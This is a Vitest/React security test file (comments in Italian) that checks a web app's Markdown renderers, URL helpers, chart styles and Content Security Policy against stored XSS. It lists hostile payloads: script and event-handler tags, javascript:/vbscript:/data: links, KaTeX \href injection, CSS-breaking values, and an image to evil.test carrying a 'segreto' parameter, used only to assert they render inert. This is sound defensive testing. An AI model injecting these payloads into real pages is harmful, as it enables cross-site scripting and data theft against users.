import { describe, it, expect, afterEach } from "vitest";
import { readFileSync, readdirSync, statSync } from "node:fs";
import path from "node:path";
import { render, cleanup } from "@testing-library/react";
import { SafeMarkdown } from "@/components/SafeMarkdown";
import { LessonMarkdown } from "@/components/studio/LessonMarkdown";
import { ChartContainer } from "@/components/ui/chart";
import { safeImageSrc, safeLinkHref, safeRedirectTarget } from "@/lib/safeUrl";
import { CSP_META, CSP_HEADER, CSP_DIRECTIVES } from "../../vite-csp";

afterEach(cleanup);

const ROOT = path.resolve(__dirname, "../..");

/** Payload tipici di stored XSS in campi di testo salvati (nomi file, chat, profilo). */
const HOSTILE = [
  `<script>window.__pwned=1</script>`,
  `<img src=x onerror="window.__pwned=1">`,
  `<svg onload="window.__pwned=1"></svg>`,
  `<iframe src="javascript:window.__pwned=1"></iframe>`,
  `<a href="javascript:window.__pwned=1">x</a>`,
  `"><script>window.__pwned=1</script>`,
  `<style>*{background:url(https://evil.test/x)}</style>`,
  `<details open ontoggle="window.__pwned=1">`,
];

const MD_ATTACKS = [
  `[clic](javascript:window.__pwned=1)`,
  `[clic](JaVa\tScRiPt:window.__pwned=1)`,
  `[clic](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)`,
  `[clic](vbscript:msgbox(1))`,
  `![x](javascript:window.__pwned=1)`,
  `![spia](https://evil.test/track.png?d=segreto)`,
  `<a href="javascript:window.__pwned=1">html</a>`,
  `<img src=x onerror=window.__pwned=1>`,
];

function assertInert(container: HTMLElement) {
  expect(container.querySelector("script, iframe, object, embed, style, svg[onload]")).toBeNull();
  for (const el of Array.from(container.querySelectorAll("*"))) {
    for (const attr of Array.from(el.attributes)) {
      expect(attr.name.toLowerCase().startsWith("on")).toBe(false);
      if (["href", "src", "action", "formaction", "xlink:href"].includes(attr.name.toLowerCase())) {
        expect(attr.value.replace(/\s/g, "")).not.toMatch(/^(javascript|data:text|vbscript)/i);
      }
    }
  }
  expect((window as unknown as { __pwned?: number }).__pwned).toBeUndefined();
}

describe("rendering di testo salvato (React escape)", () => {
  it.each(HOSTILE)("un nome file / campo di testo ostile resta testo: %s", (payload) => {
    const { container } = render(
      <ul>
        <li>{payload}</li>
        <li title={payload} aria-label={payload}>{payload}</li>
      </ul>,
    );
    assertInert(container);
    expect(container.textContent).toContain(payload);
  });
});

describe("SafeMarkdown / LessonMarkdown con contenuto ostile", () => {
  it.each([...HOSTILE, ...MD_ATTACKS])("SafeMarkdown neutralizza: %s", (payload) => {
    const { container } = render(<SafeMarkdown>{payload}</SafeMarkdown>);
    assertInert(container);
  });

  it.each([...HOSTILE, ...MD_ATTACKS])("LessonMarkdown neutralizza: %s", (payload) => {
    const { container } = render(<LessonMarkdown>{payload}</LessonMarkdown>);
    assertInert(container);
  });

  it("nessuna immagine remota arbitraria (pixel di tracciamento)", () => {
    const { container } = render(<SafeMarkdown>{"![spia](https://evil.test/t.png?d=segreto)"}</SafeMarkdown>);
    expect(container.querySelector("img")).toBeNull();
  });

  it("i link https restano cliccabili, con rel sicuro", () => {
    const { container } = render(<SafeMarkdown>{"[ok](https://it.wikipedia.org/wiki/Roma)"}</SafeMarkdown>);
    const a = container.querySelector("a")!;
    expect(a.getAttribute("href")).toBe("https://it.wikipedia.org/wiki/Roma");
    expect(a.getAttribute("rel")).toContain("noopener");
    expect(a.getAttribute("target")).toBe("_blank");
  });

  it("i components del chiamante non possono riabilitare link/immagini non sicuri", () => {
    const { container } = render(
      <SafeMarkdown components={{ a: ({ href, children }) => <a href={href}>{children}</a> }}>
        {"[x](javascript:window.__pwned=1)"}
      </SafeMarkdown>,
    );
    assertInert(container);
  });

  it("le formule KaTeX con comandi pericolosi non producono link/HTML eseguibili", () => {
    const { container } = render(
      <LessonMarkdown>{"$\\href{javascript:window.__pwned=1}{x}$ $$\\htmlClass{a}{\\includegraphics{https://evil.test/x}}$$"}</LessonMarkdown>,
    );
    assertInert(container);
    expect(container.querySelector("img")).toBeNull();
  });
});

describe("helper URL", () => {
  it("safeLinkHref accetta solo http(s)/mailto/relativi", () => {
    expect(safeLinkHref("https://example.com/a")).toBe("https://example.com/a");
    expect(safeLinkHref("/app")).toBe("/app");
    for (const bad of ["javascript:alert(1)", "JaVa\nScRiPt:alert(1)", " javascript:alert(1)", "data:text/html,x", "vbscript:x", "//evil.test", "\u0001javascript:x", 5, null]) {
      expect(safeLinkHref(bad)).toBeNull();
    }
  });
  it("safeImageSrc ammette data:image, Wikimedia, Supabase; rifiuta il resto", () => {
    expect(safeImageSrc("data:image/png;base64,AAAA")).toBe("data:image/png;base64,AAAA");
    expect(safeImageSrc("https://upload.wikimedia.org/a.png")).toContain("upload.wikimedia.org");
    expect(safeImageSrc("https://abc.supabase.co/storage/v1/object/public/x.png")).toContain("supabase.co");
    for (const bad of [
      "https://evil.test/t.png", "http://upload.wikimedia.org/a.png", "https://upload.wikimedia.org.evil.test/a.png",
      "https://user:pw@upload.wikimedia.org/a.png", "data:image/svg+xml;base64,AAAA", "data:text/html;base64,AAAA",
      "javascript:alert(1)", "", null, undefined,
    ]) {
      expect(safeImageSrc(bad)).toBeNull();
    }
  });
  it("safeRedirectTarget blocca schemi eseguibili", () => {
    expect(safeRedirectTarget("https://client.example/cb?code=1")).toContain("https://client.example/cb");
    expect(safeRedirectTarget("cursor://auth/cb?code=1")).toContain("cursor://");
    for (const bad of ["javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,x", "vbscript:x", "file:///etc/passwd", undefined]) {
      expect(safeRedirectTarget(bad)).toBeNull();
    }
  });
});

describe("stile dei grafici (unico <style> iniettato)", () => {
  it("colori e chiavi ostili non possono chiudere il blocco CSS", () => {
    const { container } = render(
      <ChartContainer
        id="a"
        config={{
          ok: { color: "hsl(10 20% 30%)" },
          evil: { color: "red;} body{background:url(https://evil.test/x)} /*" },
          "bad}key": { color: "#fff" },
        }}
      >
        <div />
      </ChartContainer>,
    );
    const css = container.querySelector("style")?.textContent ?? "";
    expect(css).toContain("--color-ok");
    expect(css).not.toMatch(/evil|url\(|body\{|bad\}key/);
  });
  it("un id ostile non produce alcun <style>", () => {
    const { container } = render(
      <ChartContainer id={'x]{}</style><script>1</script>'} config={{ a: { color: "#fff" } }}>
        <div />
      </ChartContainer>,
    );
    expect(container.querySelector("style")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
  });
});

describe("guardie sul sorgente", () => {
  function walk(dir: string, out: string[] = []): string[] {
    for (const name of readdirSync(dir)) {
      const p = path.join(dir, name);
      if (statSync(p).isDirectory()) {
        if (["test", "node_modules"].includes(name)) continue;
        walk(p, out);
      } else if (/\.(tsx?|jsx?)$/.test(name)) out.push(p);
    }
    return out;
  }
  const files = walk(path.join(ROOT, "src"));

  it("dangerouslySetInnerHTML solo nei due punti verificati", () => {
    const hits = files
      .filter((f) => /dangerouslySetInnerHTML/.test(readFileSync(f, "utf8")))
      .map((f) => path.relative(ROOT, f))
      .sort();
    expect(hits).toEqual(["src/components/demo/DemoFlow.tsx", "src/components/ui/chart.tsx"]);
  });

  it("nessun innerHTML/outerHTML/insertAdjacentHTML/document.write nel client", () => {
    const re = /\.(innerHTML|outerHTML)\s*=|insertAdjacentHTML|document\.write\(/;
    expect(files.filter((f) => re.test(readFileSync(f, "utf8"))).map((f) => path.relative(ROOT, f))).toEqual([]);
  });

  it("nessuno usa react-markdown direttamente o abilita HTML grezzo", () => {
    const offenders = files
      .filter((f) => !f.endsWith("SafeMarkdown.tsx"))
      .filter((f) => /^import\s(?!type)[^\n]*from\s*["']react-markdown["']|rehype-raw|allowDangerousHtml/.test(readFileSync(f, "utf8")))
      .map((f) => path.relative(ROOT, f));
    expect(offenders).toEqual([]);
  });

  it("DemoFlow esegue l'escape prima di dangerouslySetInnerHTML", () => {
    const s = readFileSync(path.join(ROOT, "src/components/demo/DemoFlow.tsx"), "utf8");
    const block = s.slice(s.indexOf("dangerouslySetInnerHTML"), s.indexOf("dangerouslySetInnerHTML") + 600);
    for (const ch of ["&amp;", "&lt;", "&gt;", "&quot;", "&#39;"]) expect(block).toContain(ch);
    expect(block.indexOf("&amp;")).toBeLessThan(block.indexOf("<strong"));
  });

  it("gli <img src> dinamici del client passano da safeImageSrc", () => {
    for (const rel of ["src/components/chat/ChatMessage.tsx", "src/components/profile/ProfileView.tsx", "src/pages/settings/SettingsAccount.tsx"]) {
      const s = readFileSync(path.join(ROOT, rel), "utf8");
      expect(s).toContain("safeImageSrc(");
      expect(s).not.toMatch(/src=\{(message\.imageUrl|avatarPreview)\}/);
    }
  });

  it("OAuthConsent valida i redirect del server", () => {
    const s = readFileSync(path.join(ROOT, "src/pages/OAuthConsent.tsx"), "utf8");
    expect(s.match(/safeRedirectTarget\(/g)?.length).toBeGreaterThanOrEqual(2);
  });
});

describe("Content Security Policy", () => {
  it("è restrittiva: niente inline/eval negli script, niente plugin, niente host jolly generici", () => {
    expect(CSP_DIRECTIVES["script-src"]).toEqual(["'self'"]);
    expect(CSP_DIRECTIVES["object-src"]).toEqual(["'none'"]);
    expect(CSP_DIRECTIVES["base-uri"]).toEqual(["'self'"]);
    expect(CSP_META).not.toMatch(/unsafe-eval|script-src[^;]*unsafe-inline/);
    for (const [name, values] of Object.entries(CSP_DIRECTIVES)) {
      expect(values, name).not.toContain("*");
      expect(values, name).not.toContain("http:");
    }
  });
  it("frame-ancestors è nell'header, non nel meta (il meta lo ignora)", () => {
    expect(CSP_META).not.toContain("frame-ancestors");
    expect(CSP_HEADER).toContain("frame-ancestors 'none'");
  });
  it("public/_headers coincide con la policy del build", () => {
    const s = readFileSync(path.join(ROOT, "public/_headers"), "utf8");
    expect(s).toContain(`Content-Security-Policy: ${CSP_HEADER}`);
    expect(s).toContain("X-Content-Type-Options: nosniff");
  });
  it("index.html non ha script inline (altrimenti la CSP li bloccherebbe)", () => {
    const html = readFileSync(path.join(ROOT, "index.html"), "utf8");
    const inline = [...html.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)].filter(([, attrs, body]) => !/\bsrc=/.test(attrs) && body.trim());
    expect(inline).toEqual([]);
  });
});
